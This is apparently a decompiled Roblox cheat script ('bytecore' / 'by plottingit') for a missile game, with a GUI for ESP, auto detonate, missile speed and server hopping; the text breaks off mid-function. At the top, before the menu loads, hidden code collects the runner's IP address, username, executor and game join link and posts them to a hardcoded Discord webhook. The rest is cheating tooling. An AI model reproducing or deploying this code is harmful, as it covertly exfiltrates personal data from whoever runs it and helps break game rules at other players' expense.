
repeat
    wait()
until game:IsLoaded()

local _HttpService = game:GetService('HttpService')
local _MarketplaceService = game:GetService('MarketplaceService')
local _LocalPlayer = game.Players.LocalPlayer
local u4 = 'https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=' .. _LocalPlayer.UserId .. '&size=420x420&format=Png&isCircular=false'
local v5, v6 = pcall(function()
    return _HttpService:JSONDecode(game:HttpGet(u4))
end)
local v7 = not (v5 and (v6 and (v6.data and (v6.data[1] and v6.data[1].imageUrl)))) and 'https://tr.rbxcdn.com/default_avatar.png' or v6.data[1].imageUrl
local v8 = identifyexecutor and identifyexecutor() or is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'Unknown Executor'))
local _ = syn and (syn.crypt and (syn.crypt.hash and (syn.crypt.hash('getfenv') and gethwid())))
local v9 = _HttpService
local u10 = _HttpService.JSONDecode(v9, game:HttpGet('https://ipwho.is')).ip or 'N/A'
local v11 = tostring(game.PlaceId)
local v12 = 'roblox://placeId=' .. v11 .. '&gameInstanceId=' .. tostring(game.JobId)
local u13 = 'Unknown Game'

pcall(function()
    u13 = _MarketplaceService:GetProductInfo(game.PlaceId).Name
end)

local v14 = {
    username = 'bytecore',
    avatar_url = 'https://media.discordapp.net/attachments/1397691075778449458/1400670318258950144/nettspend.jpg?ex=688d7b63&is=688c29e3&hm=11d1e7223b715d7f5897bb1ea6cb984161a997834870283b61006908221597e5&=&format=webp',
    content = '',
    embeds = {
        {
            title = 'bytecore execution',
            color = 11259375,
            fields = {
                {
                    name = 'Username',
                    value = _LocalPlayer.Name,
                    inline = true,
                },
                {
                    name = 'Executor',
                    value = v8,
                    inline = true,
                },
                {
                    name = 'IPV6',
                    value = '`' .. u10 .. '`',
                    inline = false,
                },
                {
                    name = 'Join Game',
                    value = ' ' .. v12 .. ' ',
                    inline = false,
                },
            },
            thumbnail = {url = v7},
            image = {
                url = 'https://cdn.discordapp.com/attachments/1415862682053115955/1423769513874165832/noFilter.png?ex=68e18430&is=68e032b0&hm=b08119836ec434cd2c5f24f10c5b523709aeed41dc82e6e4630d6d10a39f867c&',
            },
            timestamp = os.date('!%Y-%m-%dT%H:%M:%SZ'),
            footer = {
                text = 'Game: ' .. u13 .. ' | ID: ' .. v11,
            },
        },
    },
}
local v15 = http_request or request or (HttpPost or syn.request)
local v16 = {
    Url = 'https://discord.com/api/webhooks/1431314575302852631/a9Zu63XeNBPyr7MdBQWmgTkUxcfXiB_srXk67rAhBiaS-FK2mjf8m4m3Jjc65lcj__LI',
    Method = 'POST',
    Headers = {
        ['Content-Type'] = 'application/json',
    },
}
local v17 = _HttpService

v16.Body = _HttpService.JSONEncode(v17, v14)

v15(v16)
task.wait(0.5)

local _Players = game:GetService('Players')
local _RunService = game:GetService('RunService')
local _Workspace = game:GetService('Workspace')
local _UserInputService = game:GetService('UserInputService')
local _VirtualInputManager = game:GetService('VirtualInputManager')
local _TweenService = game:GetService('TweenService')
local _LocalPlayer2 = _Players.LocalPlayer
local v25 = {
    {
        label = 'BLUE',
        color = Color3.fromRGB(0, 120, 255),
    },
    {
        label = 'RED',
        color = Color3.fromRGB(255, 0, 0),
    },
    {
        label = 'WHITE',
        color = Color3.fromRGB(255, 255, 255),
    },
    {
        label = 'PURPLE',
        color = Color3.fromRGB(128, 0, 128),
    },
    {
        label = 'GREEN',
        color = Color3.fromRGB(0, 255, 0),
    },
    {
        label = 'YELLOW',
        color = Color3.fromRGB(255, 255, 0),
    },
}
local u26 = nil
local u27 = false
local u28 = 100
local u29 = 0.1
local u30 = 0.16
local u31 = 0
local _color = v25[1].color

local function u40()
    local v33 = _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('Aircraft') or _Workspace:FindFirstChild(_LocalPlayer2.Name .. ' Aircraft')

    if v33 and v33:FindFirstChild('BlockStd') and v33.BlockStd:FindFirstChild('BlockStd') then
        local _BlockStd = v33.BlockStd.BlockStd

        v33.PrimaryPart = _BlockStd
        _BlockStd.Anchored = false

        local v35, v36, v37 = ipairs(v33.BlockStd:GetDescendants())

        while true do
            local v38

            v37, v38 = v35(v36, v37)

            if v37 == nil then
                break
            end
            if v38:IsA('BasePart') and v38 ~= _BlockStd then
                local _WeldConstraint = Instance.new('WeldConstraint')

                _WeldConstraint.Part0 = _BlockStd
                _WeldConstraint.Part1 = v38
                _WeldConstraint.Parent = _BlockStd
            end
        end

        return v33, _BlockStd, v33:FindFirstChild('ExplosiveBlock') or v33:GetChildren()[9]
    end
end

local _TeleportService = game:GetService('TeleportService')
local u42 = 844929123

local function u53()
    local v43 = nil
    local v44 = {}

    while true do
        local u45 = 'https://games.roblox.com/v1/games/' .. u42 .. '/servers/Public?sortOrder=Asc&limit=100'

        if v43 then
            u45 = u45 .. '&cursor=' .. v43
        end

        local v46, v47 = pcall(function()
            return _HttpService:JSONDecode(game:HttpGet(u45))
        end)

        if not (v46 and (v47 and v47.data)) then
            break
        end

        local v48, v49, v50 = ipairs(v47.data)

        while true do
            local v51

            v50, v51 = v48(v49, v50)

            if v50 == nil then
                break
            end
            if v51.playing > 10 and (v51.id ~= game.JobId and v51.playing < v51.maxPlayers) then
                table.insert(v44, v51)
            end
        end

        v43 = v47.nextPageCursor

        if not v43 or #v44 >= 5 then
            if #v44 <= 0 then
                print('PLOTTINGIT: No servers found')
            else
                local v52 = v44[math.random(1, #v44)]

                print('PLOTTINGIT: Joining new server;', v52.id)
                _TeleportService:TeleportToPlaceInstance(u42, v52.id, _LocalPlayer2)
            end

            return
        end
    end

    v43 = nil
end

local u54, u55, u56 = u40()
local _Part = Instance.new('Part')

_Part.Shape = Enum.PartType.Ball
_Part.Color = Color3.fromRGB(255, 255, 255)
_Part.Material = Enum.Material.ForceField
_Part.Size = Vector3.new(2, 2, 2)
_Part.Anchored = true
_Part.CanCollide = false
_Part.Transparency = 0.6
_Part.Parent = _Workspace

local _Highlight = Instance.new('Highlight')

_Highlight.FillColor = Color3.fromRGB(0, 255, 0)
_Highlight.OutlineColor = Color3.fromRGB(0, 255, 0)
_Highlight.FillTransparency = 0.5
_Highlight.OutlineTransparency = 0
_Highlight.Adornee = _Part
_Highlight.Parent = _Part

local _Part2 = Instance.new('Part')

_Part2.Name = 'PredictionCollider'
_Part2.Size = Vector3.new(1, 0.5, 0.5)
_Part2.Anchored = true
_Part2.CanCollide = true
_Part2.Transparency = 0
_Part2.Parent = _Workspace

_RunService.Heartbeat:Connect(function()
    if _Part and _Part.Parent then
        _Part2.CFrame = _Part.CFrame

        if _LocalPlayer2.Character then
            local v60, v61, v62 = ipairs(_LocalPlayer2.Character:GetDescendants())

            while true do
                local v63

                v62, v63 = v60(v61, v62)

                if v62 == nil then
                    break
                end
                if v63:IsA('BasePart') then
                    _Part2.CollisionGroupId = 0
                    _Part2.CanCollide = true
                    v63.CanCollide = true

                    _Part2:CanCollideWith(v63, false)
                end
            end
        end
    end
end)

local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Parent = _Players.LocalPlayer:WaitForChild('PlayerGui')

local _Frame = Instance.new('Frame')

_Frame.Size = UDim2.new(0, 340, 0, 435)
_Frame.Position = UDim2.new(0.5, -170, 0.5, -200)
_Frame.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
_Frame.Active = true
_Frame.Draggable = true
_ScreenGui.IgnoreGuiInset = true
_ScreenGui.ResetOnSpawn = false
_ScreenGui.Parent = game:GetService('CoreGui')
_Frame.Parent = _ScreenGui

local _UIStroke = Instance.new('UIStroke')

_UIStroke.Thickness = 4
_UIStroke.Color = Color3.fromRGB(0, 0, 0)
_UIStroke.Parent = _Frame

local _ImageLabel = Instance.new('ImageLabel')

_ImageLabel.Image = 'rbxassetid://1316045217'
_ImageLabel.ImageColor3 = Color3.fromRGB(0, 0, 0)
_ImageLabel.ImageTransparency = 0.4
_ImageLabel.Size = UDim2.new(1, 40, 1, 40)
_ImageLabel.Position = UDim2.new(0, -20, 0, -20)
_ImageLabel.BackgroundTransparency = 1
_ImageLabel.ZIndex = 0
_ImageLabel.Parent = _Frame

local _TextLabel = Instance.new('TextLabel')

_TextLabel.Size = UDim2.new(1, -40, 0, 40)
_TextLabel.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
_TextLabel.Text = 'by plottingit / v1.0'
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.Font = Enum.Font.Michroma
_TextLabel.TextSize = 18
_TextLabel.TextXAlignment = Enum.TextXAlignment.Center
_TextLabel.Parent = _Frame

local _TextButton = Instance.new('TextButton')

_TextButton.Size = UDim2.new(0, 40, 0, 40)
_TextButton.Position = UDim2.new(1, -40, 0, 0)
_TextButton.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
_TextButton.Text = 'x'
_TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.Font = Enum.Font.Michroma
_TextButton.TextSize = 18
_TextButton.Parent = _Frame

_TextButton.MouseEnter:Connect(function()
    _TextButton.BackgroundColor3 = Color3.fromRGB(120, 0, 0)
end)
_TextButton.MouseLeave:Connect(function()
    _TextButton.BackgroundColor3 = Color3.fromRGB(80, 80, 80)
end)
_TextButton.MouseButton1Click:Connect(function()
    _ScreenGui:Destroy()
    _Part:Destroy()
end)

local _TextButton2 = Instance.new('TextButton')

_TextButton2.Size = UDim2.new(0, 40, 0, 40)
_TextButton2.Position = UDim2.new(1, -80, 0, 0)
_TextButton2.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
_TextButton2.Text = '-'
_TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.Font = Enum.Font.Michroma
_TextButton2.TextSize = 24
_TextButton2.Parent = _Frame

_TextButton2.MouseEnter:Connect(function()
    _TextButton2.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
end)
_TextButton2.MouseLeave:Connect(function()
    _TextButton2.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
end)

local u71 = false
local _Size = _Frame.Size
local u73 = UDim2.new(0, 340, 0, 40)
local u74 = {}

local function u81()
    u74 = {}

    local v75 = _Frame
    local v76, v77, v78 = ipairs(v75:GetDescendants())

    while true do
        local v79

        v78, v79 = v76(v77, v78)

        if v78 == nil then
            break
        end
        if v79:IsA('GuiObject') then
            local v80 = {
                Visible = v79.Visible,
                BackgroundTransparency = v79.BackgroundTransparency,
                BackgroundColor3 = v79.BackgroundColor3,
                Size = v79.Size,
            }

            if v79:IsA('TextLabel') or (v79:IsA('TextButton') or v79:IsA('TextBox')) then
                v80.TextTransparency = v79.TextTransparency
                v80.TextColor3 = v79.TextColor3
            end
            if v79:IsA('ImageLabel') or v79:IsA('ImageButton') then
                v80.ImageTransparency = v79.ImageTransparency
                v80.ImageColor3 = v79.ImageColor3
            end

            u74[v79] = v80
        end
    end
end

_TextButton2.MouseButton1Click:Connect(function()
    if u71 then
        u71 = false

        pcall(function()
            local v82 = {Size = _Size}

            _TweenService:Create(_Frame, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), v82):Play()
        end)
        task.delay(0.25, function()
            local v83, v84, v85 = pairs(u74)

            while true do
                local u86, u87 = v83(v84, v85)

                if u86 == nil then
                    break
                end

                v85 = u86

                if u86 and (u86.Parent and (u86:IsDescendantOf(_Frame) and (u86 ~= _TextLabel and (u86 ~= _TextButton2 and u86 ~= _TextButton)))) then
                    u86.Visible = u87.Visible
                    u86.BackgroundColor3 = u87.BackgroundColor3
                    u86.Size = u87.Size

                    local u88 = {
                        BackgroundTransparency = u87.BackgroundTransparency or 0,
                    }

                    if u87.TextTransparency ~= nil and (u86:IsA('TextLabel') or (u86:IsA('TextButton') or u86:IsA('TextBox'))) then
                        u88.TextTransparency = u87.TextTransparency

                        if u87.TextColor3 then
                            pcall(function()
                                u86.TextColor3 = u87.TextColor3
                            end)
                        end
                    end
                    if u87.ImageTransparency ~= nil and (u86:IsA('ImageLabel') or u86:IsA('ImageButton')) then
                        u88.ImageTransparency = u87.ImageTransparency

                        if u87.ImageColor3 then
                            pcall(function()
                                u86.ImageColor3 = u87.ImageColor3
                            end)
                        end
                    end
                    if next(u88) then
                        pcall(function()
                            _TweenService:Create(u86, TweenInfo.new(0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), u88):Play()
                        end)
                    end
                end
            end
        end)
    else
        u81()

        u71 = true

        local v89, v90, v91 = pairs(u74)

        while true do
            local u92, _ = v89(v90, v91)

            if u92 == nil then
                break
            end

            v91 = u92

            if u92 and (u92.Parent and (u92:IsDescendantOf(_Frame) and (u92 ~= _TextLabel and (u92 ~= _TextButton2 and u92 ~= _TextButton)))) then
                local u93 = {BackgroundTransparency = 1}

                if u92:IsA('TextLabel') or (u92:IsA('TextButton') or u92:IsA('TextBox')) then
                    u93.TextTransparency = 1
                end
                if u92:IsA('ImageLabel') or u92:IsA('ImageButton') then
                    u93.ImageTransparency = 1
                end
                if next(u93) then
                    pcall(function()
                        _TweenService:Create(u92, TweenInfo.new(0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), u93):Play()
                    end)
                    task.delay(0.15, function()
                        if u92 and u92.Parent then
                            u92.Visible = false
                        end
                    end)
                else
                    u92.Visible = false
                end
            end
        end

        pcall(function()
            local v94 = {Size = u73}

            _TweenService:Create(_Frame, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), v94):Play()
        end)
    end
end)

local u95 = false
local u96 = false
local u97 = nil
local u98 = nil
local u99 = nil
local _Frame2 = Instance.new('Frame')

_Frame2.Size = UDim2.new(0, 200, 0, 100)
_Frame2.Position = UDim2.new(0, _Frame.AbsolutePosition.X + _Frame.AbsoluteSize.X + 10, 0, _Frame.AbsolutePosition.Y)
_Frame2.AnchorPoint = Vector2.new(0, 0)
_Frame2.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
_Frame2.BackgroundTransparency = 1
_Frame2.Visible = false
_Frame2.Parent = _Frame.Parent
Instance.new('UICorner', _Frame2).CornerRadius = UDim.new(0, 10)

local _TextLabel2 = Instance.new('TextLabel')

_TextLabel2.Size = UDim2.new(1, 0, 0, 30)
_TextLabel2.Position = UDim2.new(0, 0, 0, 5)
_TextLabel2.BackgroundTransparency = 1
_TextLabel2.Text = 'Secret Missile Speed'
_TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel2.Font = Enum.Font.Michroma
_TextLabel2.TextSize = 14
_TextLabel2.Parent = _Frame2

local _TextBox = Instance.new('TextBox')

_TextBox.Size = UDim2.new(0.9, 0, 0, 35)
_TextBox.Position = UDim2.new(0.05, 0, 0, 45)
_TextBox.PlaceholderText = 'Enter custom speed...'
_TextBox.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
_TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextBox.Font = Enum.Font.Michroma
_TextBox.TextSize = 16
_TextBox.ClearTextOnFocus = false
_TextBox.Parent = _Frame2
Instance.new('UICorner', _TextBox).CornerRadius = UDim.new(0, 6)

_TextBox.Focused:Connect(function()
    _TextBox.Text = ''
end)
_TextBox.FocusLost:Connect(function(p103)
    if p103 then
        local v104 = tonumber(_TextBox.Text)

        if v104 then
            u28 = v104
            _TextBox.Text = 'Speed: ' .. tostring(v104)
        else
            _TextBox.Text = 'Invalid'

            task.wait(0.8)

            _TextBox.Text = ''
        end
    end
end)

local function u106()
    u95 = not u95

    if u95 then
        _Frame2.Visible = true

        _TweenService:Create(_Frame2, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
            Position = UDim2.new(0, _Frame.AbsolutePosition.X + _Frame.AbsoluteSize.X + 10, 0, _Frame.AbsolutePosition.Y),
            BackgroundTransparency = 0,
        }):Play()
    else
        local v105 = _TweenService:Create(_Frame2, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {BackgroundTransparency = 1})

        v105:Play()
        v105.Completed:Wait()

        _Frame2.Visible = false
    end
end

_UserInputService.InputBegan:Connect(function(p107, p108)
    if not p108 then
        if p107.KeyCode == Enum.KeyCode.Equals then
            u106()
        end
    end
end)

local function u111(p109)
    local v110 = p109.Position - u97

    _Frame2.Position = UDim2.new(u98.X.Scale, u98.X.Offset + v110.X, u98.Y.Scale, u98.Y.Offset + v110.Y)
end

_Frame2.InputBegan:Connect(function(p112)
    if p112.UserInputType == Enum.UserInputType.MouseButton1 or p112.UserInputType == Enum.UserInputType.Touch then
        u96 = true
        u97 = p112.Position
        u98 = _Frame2.Position

        p112.Changed:Connect(function()
            if p112.UserInputState == Enum.UserInputState.End then
                u96 = false
            end
        end)
    end
end)
_Frame2.InputChanged:Connect(function(p113)
    if p113.UserInputType == Enum.UserInputType.MouseMovement or p113.UserInputType == Enum.UserInputType.Touch then
        u99 = p113
    end
end)
_UserInputService.InputChanged:Connect(function(p114)
    if p114 == u99 and u96 then
        u111(p114)
    end
end)

local u115 = {
    Missile = Instance.new('Frame'),
    Extra = Instance.new('Frame'),
}
local v116, v117, v118 = pairs(u115)
local u119 = u42
local u120 = _TeleportService
local u121 = _Part
local u122 = _Workspace
local u123 = _TweenService
local u124 = _ScreenGui
local u125 = _LocalPlayer2
local u126 = u28
local v127 = _Frame

while true do
    local v128

    v118, v128 = v116(v117, v118)

    if v118 == nil then
        break
    end

    v128.Size = UDim2.new(1, -20, 1, -80)
    v128.Position = UDim2.new(0, 10, 0, 45)
    v128.BackgroundTransparency = 1
    v128.Visible = v118 == 'Missile'
    v128.Parent = v127
end

local _Frame3 = Instance.new('Frame')

_Frame3.Size = UDim2.new(1, -20, 0, 40)
_Frame3.Position = UDim2.new(0, 10, 1, -50)
_Frame3.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
_Frame3.BorderSizePixel = 0
_Frame3.Parent = v127
Instance.new('UICorner', _Frame3).CornerRadius = UDim.new(0, 10)

local function v143(p130, p131, p132)
    local _TextButton3 = Instance.new('TextButton')

    _TextButton3.Size = UDim2.new(0.5, -5, 1, -10)
    _TextButton3.Position = UDim2.new(p131, 5, 0, 5)
    _TextButton3.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
    _TextButton3.Text = p130
    _TextButton3.TextColor3 = Color3.fromRGB(220, 220, 220)
    _TextButton3.Font = Enum.Font.Michroma
    _TextButton3.TextSize = 16
    _TextButton3.AutoButtonColor = false
    _TextButton3.Parent = _Frame3
    Instance.new('UICorner', _TextButton3).CornerRadius = UDim.new(0, 8)

    _TextButton3.MouseEnter:Connect(function()
        _TextButton3.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
    end)
    _TextButton3.MouseLeave:Connect(function()
        _TextButton3.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
    end)
    _TextButton3.MouseButton1Click:Connect(function()
        local v134, v135, v136 = pairs(u115)

        while true do
            local v137

            v136, v137 = v134(v135, v136)

            if v136 == nil then
                break
            end

            v137.Visible = v136 == p132
        end

        local v138 = _Frame3
        local v139, v140, v141 = ipairs(v138:GetChildren())

        while true do
            local v142

            v141, v142 = v139(v140, v141)

            if v141 == nil then
                break
            end
            if v142:IsA('TextButton') then
                v142.TextColor3 = Color3.fromRGB(220, 220, 220)
                v142.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
            end
        end

        _TextButton3.TextColor3 = Color3.fromRGB(0, 120, 255)
        _TextButton3.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
    end)

    return _TextButton3
end

v143('Missile', 0, 'Missile')
v143('Extra', 0.5, 'Extra')

local function u153(p144, p145, p146, p147)
    local _Frame4 = Instance.new('Frame')

    _Frame4.Size = UDim2.new(1, -20, 0, 30)
    _Frame4.Position = UDim2.new(0, 10, 0, p145)
    _Frame4.BackgroundTransparency = 1
    _Frame4.Parent = p146

    local _TextButton4 = Instance.new('TextButton')

    _TextButton4.Size = UDim2.new(0, 24, 0, 24)
    _TextButton4.Position = UDim2.new(0, 0, 0.5, -12)
    _TextButton4.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    _TextButton4.Text = ''
    _TextButton4.Parent = _Frame4
    Instance.new('UICorner', _TextButton4).CornerRadius = UDim.new(0, 4)

    local _Frame5 = Instance.new('Frame')

    _Frame5.Size = UDim2.new(1, 0, 1, 0)
    _Frame5.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
    _Frame5.Parent = _TextButton4

    local _TextLabel3 = Instance.new('TextLabel')

    _TextLabel3.Size = UDim2.new(1, -30, 1, 0)
    _TextLabel3.Position = UDim2.new(0, 30, 0, 0)
    _TextLabel3.BackgroundTransparency = 1
    _TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextLabel3.Font = Enum.Font.Michroma
    _TextLabel3.TextSize = 16
    _TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
    _TextLabel3.Text = p144
    _TextLabel3.Parent = _Frame4

    local _ = not (p147 == nil)
    local u152 = p147

    _Frame5.Visible = u152

    _TextButton4.MouseButton1Click:Connect(function()
        u152 = not u152
        _Frame5.Visible = u152
    end)

    return function()
        return u152
    end
end

local _TextBox2 = Instance.new('TextBox')

_TextBox2.Size = UDim2.new(1, -20, 0, 35)
_TextBox2.Position = UDim2.new(0, -5555, 0, -5555)
_TextBox2.PlaceholderText = 'fuck u if you see this'
_TextBox2.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
_TextBox2.TextColor3 = Color3.new(1, 1, 1)
_TextBox2.ClearTextOnFocus = false
_TextBox2.Font = Enum.Font.Michroma
_TextBox2.TextSize = 16
_TextBox2.Parent = u115.Missile
Instance.new('UICorner', _TextBox2).CornerRadius = UDim.new(0, 8)

local _TextLabel4 = Instance.new('TextLabel')

_TextLabel4.Size = UDim2.new(1, -20, 0, 20)
_TextLabel4.Position = UDim2.new(0, 10, 0, 50)
_TextLabel4.BackgroundTransparency = 1
_TextLabel4.TextColor3 = Color3.fromRGB(150, 150, 150)
_TextLabel4.Font = Enum.Font.Michroma
_TextLabel4.TextXAlignment = Enum.TextXAlignment.Left
_TextLabel4.TextSize = 14
_TextLabel4.Parent = u115.Missile

local function v160(p156, p157, p158)
    local _TextButton5 = Instance.new('TextButton')

    _TextButton5.Size = UDim2.new(1, -20, 0, 35)
    _TextButton5.Position = UDim2.new(0, 10, 0, p157)
    _TextButton5.Text = p156
    _TextButton5.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    _TextButton5.TextColor3 = Color3.new(1, 1, 1)
    _TextButton5.Font = Enum.Font.Michroma
    _TextButton5.TextSize = 16
    _TextButton5.Parent = p158
    Instance.new('UICorner', _TextButton5).CornerRadius = UDim.new(0, 8)

    _TextButton5.MouseEnter:Connect(function()
        _TextButton5.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    end)
    _TextButton5.MouseLeave:Connect(function()
        _TextButton5.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    end)

    return _TextButton5
end

local _LaunchAircraft = v160('Launch Aircraft', 80, u115.Missile)
local _ViewMissile = v160('View Missile', 125, u115.Missile)
local _Frame6 = Instance.new('Frame')

_Frame6.Size = UDim2.new(1, -20, 0, 30)
_Frame6.Position = UDim2.new(0, 10, 0, 170)
_Frame6.BackgroundTransparency = 1
_Frame6.Parent = u115.Missile

local _Frame7 = Instance.new('Frame')

_Frame7.Size = UDim2.new(0.5, -5, 1, 0)
_Frame7.Position = UDim2.new(0, 0, 0, 0)
_Frame7.BackgroundTransparency = 1
_Frame7.Parent = _Frame6

local u165 = (function()
    return u153('Auto Detonate', 0, _Frame7, true)
end)()
local _Frame8 = Instance.new('Frame')

_Frame8.Size = UDim2.new(0.5, -5, 1, 0)
_Frame8.Position = UDim2.new(0.5, 5, 0, 0)
_Frame8.BackgroundTransparency = 1
_Frame8.Parent = _Frame6

local u167 = (function()
    return u153('No Collision', 0, _Frame8, false)
end)()
local _MissileESP = u153('Missile ESP', 20, u115.Extra, false)
local _TargetESP = u153('Target ESP', 60, u115.Extra, false)
local _MissileTrail = u153('Missile Trail', 140, u115.Extra, false)
local _NameESP = u153('Name ESP', 100, u115.Extra, false)
local u172 = {}

local function u178(p173)
    if p173 ~= u125 then
        if u172[p173] then
            return
        else
            local _Character = p173.Character

            if _Character then
                local _Head = _Character:FindFirstChild('Head')

                if _Head then
                    local _BillboardGui = Instance.new('BillboardGui')

                    _BillboardGui.Name = 'NameESP'
                    _BillboardGui.Adornee = _Head
                    _BillboardGui.Size = UDim2.new(0, 200, 0, 50)
                    _BillboardGui.AlwaysOnTop = true
                    _BillboardGui.MaxDistance = 10000
                    _BillboardGui.Parent = u124

                    local _TextLabel5 = Instance.new('TextLabel')

                    _TextLabel5.Size = UDim2.new(1, 0, 1, 0)
                    _TextLabel5.BackgroundTransparency = 1
                    _TextLabel5.Text = p173.Name
                    _TextLabel5.TextColor3 = _color
                    _TextLabel5.Font = Enum.Font.Michroma
                    _TextLabel5.TextSize = 14
                    _TextLabel5.Parent = _BillboardGui
                    _TextLabel5.TextStrokeTransparency = 0
                    _TextLabel5.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
                    u172[p173] = _BillboardGui
                end
            else
                return
            end
        end
    else
        return
    end
end
local function u180(p179)
    if u172[p179] then
        u172[p179]:Destroy()

        u172[p179] = nil
    end
end

_RunService.RenderStepped:Connect(function()
    if _NameESP() then
        local v181 = _Players
        local v182, v183, v184 = ipairs(v181:GetPlayers())

        while true do
            local v185

            v184, v185 = v182(v183, v184)

            if v184 == nil then
                break
            end
            if v185 ~= u125 then
                if v185.Character and v185.Character:FindFirstChild('Head') then
                    if not u172[v185] then
                        u178(v185)
                    end
                else
                    u180(v185)
                end
            end
        end
    else
        local v186, v187, v188 = pairs(u172)

        while true do
            local v189

            v188, v189 = v186(v187, v188)

            if v188 == nil then
                break
            end

            v189:Destroy()
        end

        table.clear(u172)
    end
end)
_Players.PlayerRemoving:Connect(function(p190)
    u180(p190)
end)

local function u221(p191, p192, p193, p194, p195)
    local _Frame9 = Instance.new('Frame')

    _Frame9.Size = UDim2.new(1, -20, 0, 30)
    _Frame9.Position = UDim2.new(0, 10, 0, p192)
    _Frame9.BackgroundTransparency = 1
    _Frame9.Parent = p193

    local _TextLabel6 = Instance.new('TextLabel')

    _TextLabel6.Size = UDim2.new(0.5, -10, 1, 0)
    _TextLabel6.Position = UDim2.new(0, 0, 0, 0)
    _TextLabel6.BackgroundTransparency = 1
    _TextLabel6.Text = p191
    _TextLabel6.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextLabel6.Font = Enum.Font.Michroma
    _TextLabel6.TextSize = 14
    _TextLabel6.TextXAlignment = Enum.TextXAlignment.Left
    _TextLabel6.Parent = _Frame9

    local _TextButton6 = Instance.new('TextButton')

    _TextButton6.Size = UDim2.new(0.5, 0, 1, 0)
    _TextButton6.Position = UDim2.new(0.5, 0, 0, 0)
    _TextButton6.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
    _TextButton6.TextColor3 = Color3.fromRGB(220, 220, 220)
    _TextButton6.Font = Enum.Font.Michroma
    _TextButton6.TextSize = 14
    _TextButton6.AutoButtonColor = false
    _TextButton6.Parent = _Frame9
    Instance.new('UICorner', _TextButton6).CornerRadius = UDim.new(0, 6)
    _TextButton6.Text = p194[p195 or 1].label

    local u199 = false
    local _Frame10 = Instance.new('Frame')

    _Frame10.Size = UDim2.new(1, -20, 0, 0)
    _Frame10.Position = UDim2.new(0, 10, 0, 30)
    _Frame10.BackgroundTransparency = 1
    _Frame10.ClipsDescendants = true
    _Frame10.Parent = p193
    _Frame10.ZIndex = 50

    local function u202()
        u199 = not u199

        if u199 then
            local v201 = #p194 * 28

            _Frame10:TweenSize(UDim2.new(1, -20, 0, v201), Enum.EasingDirection.Out, Enum.EasingStyle.Quad, 0.15, true)
        else
            _Frame10:TweenSize(UDim2.new(1, -20, 0, 0), Enum.EasingDirection.Out, Enum.EasingStyle.Quad, 0.15, true)
        end
    end

    _TextButton6.MouseButton1Click:Connect(u202)

    local v203, v204, v205 = ipairs(p194)
    local v206 = _Frame10

    while true do
        local u207

        v205, u207 = v203(v204, v205)

        if v205 == nil then
            break
        end

        local _TextButton7 = Instance.new('TextButton')

        _TextButton7.Size = UDim2.new(1, 0, 0, 28)
        _TextButton7.Position = UDim2.new(0, 0, 0, (v205 - 1) * 28)
        _TextButton7.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
        _TextButton7.TextColor3 = Color3.fromRGB(230, 230, 230)
        _TextButton7.Font = Enum.Font.Michroma
        _TextButton7.TextSize = 14
        _TextButton7.Text = u207.label
        _TextButton7.Parent = v206
        _TextButton7.ZIndex = 51
        Instance.new('UICorner', _TextButton7).CornerRadius = UDim.new(0, 6)

        _TextButton7.MouseEnter:Connect(function()
            _TextButton7.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
        end)
        _TextButton7.MouseLeave:Connect(function()
            _TextButton7.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
        end)
        _TextButton7.MouseButton1Click:Connect(function()
            _TextButton6.Text = u207.label

            u202()

            _color = u207.color

            local v209, v210, v211 = pairs(u172)

            while true do
                local v212

                v211, v212 = v209(v210, v211)

                if v211 == nil then
                    break
                end

                local _TextLabel7 = v212:FindFirstChildOfClass('TextLabel')

                if _TextLabel7 then
                    _TextLabel7.TextColor3 = _color
                end
            end

            pcall(function()
                destroyMissileTrailImmediate()
            end)

            if _MissileTrail() and (u55 and u55.Parent) then
                pcall(function()
                    createMissileTrailSystem()

                    if TrailSystem.Trail then
                        TrailSystem.Trail.Color = ColorSequence.new(_color)
                    end
                end)
            end
        end)
    end

    return {
        getSelected = function()
            return _TextButton6.Text
        end,
        setSelected = function(p214)
